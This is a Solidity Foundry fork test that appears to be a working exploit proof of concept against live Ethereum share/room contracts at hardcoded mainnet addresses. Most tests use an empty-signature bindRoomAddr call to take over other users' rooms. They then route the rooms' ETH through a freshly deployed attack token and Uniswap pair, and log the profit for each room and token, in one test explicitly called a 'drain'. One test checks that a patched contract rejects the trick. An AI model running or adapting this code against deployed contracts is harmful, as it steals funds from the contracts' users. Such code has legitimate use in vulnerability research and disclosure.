// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;
import {Test} from "forge-std/Test.sol";
import {AttackToken} from "../src/AttackToken.sol";

interface IERC20 { function balanceOf(address) external view returns (uint256); function transfer(address,uint256) external returns (bool); function approve(address,uint256) external returns (bool); function decimals() external view returns (uint8); function symbol() external view returns (string memory); }
interface IWETH is IERC20 { function deposit() external payable; function withdraw(uint256) external; }
interface IOldShares {
    function getBuyPriceAfterFee(uint256,uint256) external view returns (uint256);
    function sharesSupply(uint256) external view returns (uint256);
    function roomEthBalance(uint256) external view returns (uint256);
    function masterFeeBalance(uint256) external view returns (uint256);
    function sharesPool(uint256) external view returns (uint256);
    function buyShares(uint256,uint256) external payable;
    function sellShares(uint256,uint256,uint24) external payable;
    function bindRoomAddr(uint256,bytes calldata) external payable returns (bool);
}
interface IV2Shares {
    function getBuyPriceAfterFee(uint256,uint256) external view returns (uint256);
    function sharesSupply(uint256) external view returns (uint256);
    function roomEthBalance(uint256) external view returns (uint256);
    function masterFeeBalance(uint256) external view returns (uint256);
    function sharesPool(uint256) external view returns (uint256);
    function sellToken(uint256,address,address,uint256,uint24,uint256) external;
    function excuteBuySingle(uint256,address,address,uint256,uint24,uint8,uint256) external payable;
    function bindRoomAddr(uint256,uint256,bytes calldata) external payable returns (bool);
    function buyShares(uint256,uint256,uint256,uint256,bytes calldata) external payable;
}
interface ISwapData {
    function getTokenPairBalance(uint256,address,address) external view returns (uint256);
    function getSharesTokenListByShares(uint256) external view returns (TokenPair[] memory);
    struct TokenPair { address tokenIn; address tokenOut; uint256 amountIn; }
}
interface IAttackToken is IERC20 { function mint(address,uint256) external; }
interface IUniV2Factory { function createPair(address,address) external returns (address); }
interface IUniV2Pair is IERC20 { function mint(address) external returns (uint256); function burn(address) external returns (uint256,uint256); }

contract EX79ForkTest is Test {
    address constant A875 = 0xA875755b23a38E06B669219AFf9bb79845F43EFd;
    address constant A0AAE = 0x0aae21537320170A70833ad5863cDA7772e9FcCB;
    address constant A125 = 0x1250160faC87d0a238dcE5933Cde9543962c5a7b;
    address constant SW2 = 0x0bBE0b9781143aC6761B26d0dD899F44422F9602;
    address constant SW1 = 0xB650D70EE0F45F77b78D2620D093bcD4Ef1A9A6F;
    address constant WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
    address constant MIKE = 0x516B0a03A01d32E4AEAC8d692Bc2BD254BF7360B;
    address constant FACTORY = 0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f;
    uint256 constant OLD_ROOM = 7059689498325622784;
    uint256 constant A0_MIKE_1 = 7060906875327426560;
    uint256 constant A0_MIKE_2 = 7060916809100238848;
    address attacker = address(0xA77ACCE2);

    function setUp() public { vm.deal(attacker, 20 ether); }

    function _deployPairAndSeed(AttackToken t, uint256 tokSeed, uint256 wethSeed) internal returns (IUniV2Pair pair) {
        address p = IUniV2Factory(FACTORY).createPair(address(t), WETH);
        pair = IUniV2Pair(p);
        t.mint(attacker, tokSeed);
        vm.startPrank(attacker, attacker);
        t.transfer(p, tokSeed);
        IWETH(WETH).deposit{value: wethSeed}();
        IWETH(WETH).transfer(p, wethSeed);
        pair.mint(attacker);
        vm.stopPrank();
    }
    function _burnPair(IUniV2Pair pair) internal {
        uint256 lp = pair.balanceOf(attacker);
        vm.startPrank(attacker, attacker);
        pair.transfer(address(pair), lp);
        pair.burn(attacker);
        uint256 wethOut = IERC20(WETH).balanceOf(attacker);
        if (wethOut > 0) IWETH(WETH).withdraw(wethOut);
        vm.stopPrank();
    }

    function test_live_target_cycles_1to7() public {
        emit log_named_uint("contract eth start", A125.balance);
        uint256 start = attacker.balance;
        for (uint256 i = 0; i < 7; i++) {
            uint256 beforeC = attacker.balance;
            uint256 buyPrice = IOldShares(A125).getBuyPriceAfterFee(OLD_ROOM, 1);
            vm.prank(attacker, attacker);
            IOldShares(A125).buyShares{value: buyPrice}(OLD_ROOM, 1);
            uint256 mid = attacker.balance;
            vm.prank(attacker, attacker);
            IOldShares(A125).sellShares(OLD_ROOM, 1, 3000);
            emit log_named_uint("cycle", i+1);
            emit log_named_uint("  buyPrice", buyPrice);
            emit log_named_uint("  sellProceeds", attacker.balance - mid);
            if (attacker.balance >= beforeC) {
                emit log_named_uint("  cycle profit", attacker.balance - beforeC);
            } else {
                emit log_named_uint("  cycle loss", beforeC - attacker.balance);
            }
        }
        if (attacker.balance >= start) { emit log_named_uint("total net 7 profit", attacker.balance - start); } else { emit log_named_uint("total net 7 loss", start - attacker.balance); }
        emit log_named_uint("contract eth end", A125.balance);
    }

    uint256[15] public rooms125 = [
        7059058278390636544,7059058324557340672,7059143544216297472,7059170716775690240,
        7059180384231174144,7059295341878784000,7059299789376139264,7059682056363646976,
        7059689498325622784,7059723431297757184,7059793118350094336,7059814458775908352,
        7059867912076603392,7060233961846419456,7060808218318024704];

    function test_live_all_rooms_1cycle() public {
        for (uint256 i = 0; i < 15; i++) {
            uint256 room = rooms125[i];
            uint256 snap = vm.snapshot();
            uint256 start = attacker.balance;
            uint256 bp = IOldShares(A125).getBuyPriceAfterFee(room, 1);
            vm.prank(attacker, attacker);
            (bool ok1,) = A125.call{value: bp}(abi.encodeWithSignature("buyShares(uint256,uint256)", room, 1));
            bool ok2;
            if (ok1) {
                vm.prank(attacker, attacker);
                (ok2,) = A125.call(abi.encodeWithSignature("sellShares(uint256,uint256,uint24)", room, 1, 3000));
            }
            string memory k = string.concat("room ", vm.toString(room));
            emit log_named_uint(k, ok1 ? (ok2 ? 1 : 2) : 3);
            if (attacker.balance >= start) emit log_named_uint("  profit", attacker.balance - start);
            else emit log_named_uint("  loss", start - attacker.balance);
            vm.revertTo(snap);
        }
    }

    function test_live_a0aae_mike_drain() public {
        AttackToken atk = new AttackToken();
        uint256 startEth = attacker.balance;
        IUniV2Pair pair = _deployPairAndSeed(atk, 1e24, 0.01 ether);
        uint256 bal1 = ISwapData(SW2).getTokenPairBalance(A0_MIKE_1, MIKE, WETH);
        uint256 bal2 = ISwapData(SW2).getTokenPairBalance(A0_MIKE_2, MIKE, WETH);
        vm.startPrank(attacker, attacker);
        IV2Shares(A0AAE).bindRoomAddr(A0_MIKE_1, 0, hex"");
        IV2Shares(A0AAE).sellToken(A0_MIKE_1, MIKE, WETH, bal1, 3000, 0);
        IV2Shares(A0AAE).bindRoomAddr(A0_MIKE_2, 0, hex"");
        IV2Shares(A0AAE).sellToken(A0_MIKE_2, MIKE, WETH, bal2, 3000, 0);
        uint256 roomEth1 = IV2Shares(A0AAE).roomEthBalance(A0_MIKE_1);
        uint256 roomEth2 = IV2Shares(A0AAE).roomEthBalance(A0_MIKE_2);
        IV2Shares(A0AAE).excuteBuySingle(A0_MIKE_1, WETH, address(atk), roomEth1, 3000, 2, 0);
        IV2Shares(A0AAE).excuteBuySingle(A0_MIKE_2, WETH, address(atk), roomEth2, 3000, 2, 0);
        vm.stopPrank();
        _burnPair(pair);
        emit log_named_uint("a0aae mike roomEth1", roomEth1);
        emit log_named_uint("a0aae mike roomEth2", roomEth2);
        emit log_named_uint("a0aae mike profit", attacker.balance - startEth);
    }

    // returns profit after hijacking room and selling a single token via sellToken + excuteBuySingle
    function _tryA875Token(uint256 room, address token, uint24 fee) internal returns (uint256 profit, bool sold) {
        uint256 startEth = attacker.balance;
        AttackToken atk = new AttackToken();
        IUniV2Pair pair = _deployPairAndSeed(atk, 1e24, 0.01 ether);
        uint256 bal = ISwapData(SW2).getTokenPairBalance(room, token, WETH);
        if (bal == 0) return (0, false);
        vm.startPrank(attacker, attacker);
        try IV2Shares(A875).bindRoomAddr(room, 0, hex"") returns (bool) {} catch { vm.stopPrank(); _burnPair(pair); return (0, false); }
        try IV2Shares(A875).sellToken(room, token, WETH, bal, fee, 0) {
            sold = true;
        } catch {
            vm.stopPrank(); _burnPair(pair); return (0, false);
        }
        uint256 re = IV2Shares(A875).roomEthBalance(room);
        if (re > 0) {
            try IV2Shares(A875).excuteBuySingle(room, WETH, address(atk), re, 3000, 2, 0) {} catch {}
        }
        vm.stopPrank();
        _burnPair(pair);
        profit = attacker.balance > startEth ? attacker.balance - startEth : 0;
        emit log_named_uint("    sold token", uint160(token));
        emit log_named_uint("    token bal", bal);
        emit log_named_uint("    roomEth", re);
        emit log_named_uint("    profit", profit);
    }

    function test_live_a875_interesting_tokens() public {
        // GORILLA room
        uint256 snap = vm.snapshot();
        vm.deal(attacker, 20 ether);
        (uint256 p1, bool s1) = _tryA875Token(7070996057764732928, 0x33C04Bed4533e31f2Afb8AC4a61A48Eda38C4fA0, 3000);
        emit log_named_uint("GORILLA sold", s1?1:0); emit log_named_uint("GORILLA profit", p1);
        vm.revertTo(snap);
        (uint256 p2, bool s2) = _tryA875Token(7070996057764732928, 0x390e61F798267fe7aa9BBE61Be8BB1776250D44C, 3000);
        emit log_named_uint("GORILLA room T2T2 sold", s2?1:0); emit log_named_uint("GORILLA room T2T2 profit", p2);
        vm.revertTo(snap);
        (uint256 p3, bool s3) = _tryA875Token(7062730080136536064, 0x0d02755a5700414B26FF040e1dE35D337DF56218, 3000);
        emit log_named_uint("BEND sold", s3?1:0); emit log_named_uint("BEND profit", p3);
        vm.revertTo(snap);
        (uint256 p3b, bool s3b) = _tryA875Token(7062730080136536064, 0x0d02755a5700414B26FF040e1dE35D337DF56218, 10000);
        emit log_named_uint("BEND fee10000 sold", s3b?1:0); emit log_named_uint("BEND fee10000 profit", p3b);
        vm.revertTo(snap);
        (uint256 p4, bool s4) = _tryA875Token(7064841856286273536, 0x4b1D0b9F081468D780Ca1d5d79132b64301085d1, 10000);
        emit log_named_uint("LMR fee10000 sold", s4?1:0); emit log_named_uint("LMR profit", p4);
        vm.revertTo(snap);
        (uint256 p5, bool s5) = _tryA875Token(7062047879464038400, 0x4507cEf57C46789eF8d1a19EA45f4216bae2B528, 10000);
        emit log_named_uint("TOKEN fee10000 sold", s5?1:0); emit log_named_uint("TOKEN profit", p5);
        vm.revertTo(snap);
        (uint256 p6, bool s6) = _tryA875Token(7061301807879892992, 0x4A88eBF6F76b04f5e0e71a351A22e573f636aFFE, 3000);
        emit log_named_uint("YOYO sold", s6?1:0); emit log_named_uint("YOYO profit", p6);
        vm.revertTo(snap);
        (uint256 p7, bool s7) = _tryA875Token(7065579255962345472, 0x06A4385d11b64Be7248db210ECa0A04A558608A5, 10000);
        emit log_named_uint("DOVA sold", s7?1:0); emit log_named_uint("DOVA profit", p7);
        vm.revertTo(snap);
        (uint256 p8, bool s8) = _tryA875Token(7071280861907329024, 0x273b8e7aDdDcb4de101416300FCD3688c0612A27, 10000);
        emit log_named_uint("Rait sold", s8?1:0); emit log_named_uint("Rait profit", p8);
        vm.revertTo(snap);
        (uint256 p9, bool s9) = _tryA875Token(7061199918098100224, 0x74d5b2760277e1767683c6855f2a967f1Fc8Cf06, 3000);
        emit log_named_uint("SINK sold", s9?1:0); emit log_named_uint("SINK profit", p9);
    }

    function test_live_negative_controls() public {
        // fixed 0x125016 rejects empty signature
        vm.prank(attacker, attacker);
        (bool ok,) = A125.call(abi.encodeWithSignature("bindRoomAddr(uint256,bytes)", OLD_ROOM, hex""));
        assertFalse(ok);
        emit log_named_uint("control fixed bind rejected", ok?1:0);
        // no-signature buy on 0xa875 reverts (sharesPool not claimable)
        vm.prank(attacker, attacker);
        (bool ok2,) = A875.call{value: 0.011 ether}(abi.encodeWithSignature("buyShares(uint256,uint256,uint256,uint256,bytes)", 7061313648949534720, 1, 0, 0, hex""));
        assertFalse(ok2);
        emit log_named_uint("control a875 buyShares no-sig rejected", ok2?1:0);
        // pure ETH room 705505? use 7059058278390636544 supply=1 roomEth=0.00998 -> 1 cycle should lose
        uint256 start = attacker.balance;
        uint256 room = 7059058278390636544;
        uint256 bp = IOldShares(A125).getBuyPriceAfterFee(room, 1);
        vm.prank(attacker, attacker);
        IOldShares(A125).buyShares{value: bp}(room, 1);
        vm.prank(attacker, attacker);
        IOldShares(A125).sellShares(room, 1, 3000);
        emit log_named_uint("control pure-ETH room net signed", attacker.balance >= start ? attacker.balance - start : 0);
        emit log_named_uint("control pure-ETH room loss", attacker.balance < start ? start - attacker.balance : 0);
    }

    function test_live_gorilla_reason() public {
        uint256 room = 7070996057764732928;
        address token = 0x33C04Bed4533e31f2Afb8AC4a61A48Eda38C4fA0;
        uint256 bal = ISwapData(SW2).getTokenPairBalance(room, token, WETH);
        vm.prank(attacker, attacker);
        IV2Shares(A875).bindRoomAddr(room, 0, hex"");
        vm.prank(attacker, attacker);
        (bool ok, bytes memory ret) = A875.call(abi.encodeWithSignature("sellToken(uint256,address,address,uint256,uint24,uint256)", room, token, WETH, bal, 3000, 0));
        emit log_named_uint("gorilla ok", ok?1:0);
        emit log_named_bytes("gorilla ret", ret);
    }

    function test_live_target_amount_grid() public {
        uint256[5] memory ks = [uint256(1),2,3,4,5];
        for (uint256 ki = 0; ki < 5; ki++) {
            uint256 k = ks[ki];
            uint256 snap = vm.snapshot();
            uint256 start = attacker.balance;
            for (uint256 c = 0; c < 3; c++) {
                uint256 bp = IOldShares(A125).getBuyPriceAfterFee(OLD_ROOM, k);
                vm.prank(attacker, attacker);
                (bool ok1,) = A125.call{value: bp}(abi.encodeWithSignature("buyShares(uint256,uint256)", OLD_ROOM, k));
                if (!ok1) { emit log_named_uint("grid buy failed k", k); break; }
                vm.prank(attacker, attacker);
                (bool ok2,) = A125.call(abi.encodeWithSignature("sellShares(uint256,uint256,uint24)", OLD_ROOM, k, 3000));
                if (!ok2) { emit log_named_uint("grid sell failed k", k); break; }
                if (attacker.balance >= start) emit log_named_uint(string.concat("grid k=", vm.toString(k), " cycles=", vm.toString(c+1), " profit"), attacker.balance - start);
                else emit log_named_uint(string.concat("grid k=", vm.toString(k), " cycles=", vm.toString(c+1), " loss"), start - attacker.balance);
            }
            vm.revertTo(snap);
        }
    }
}
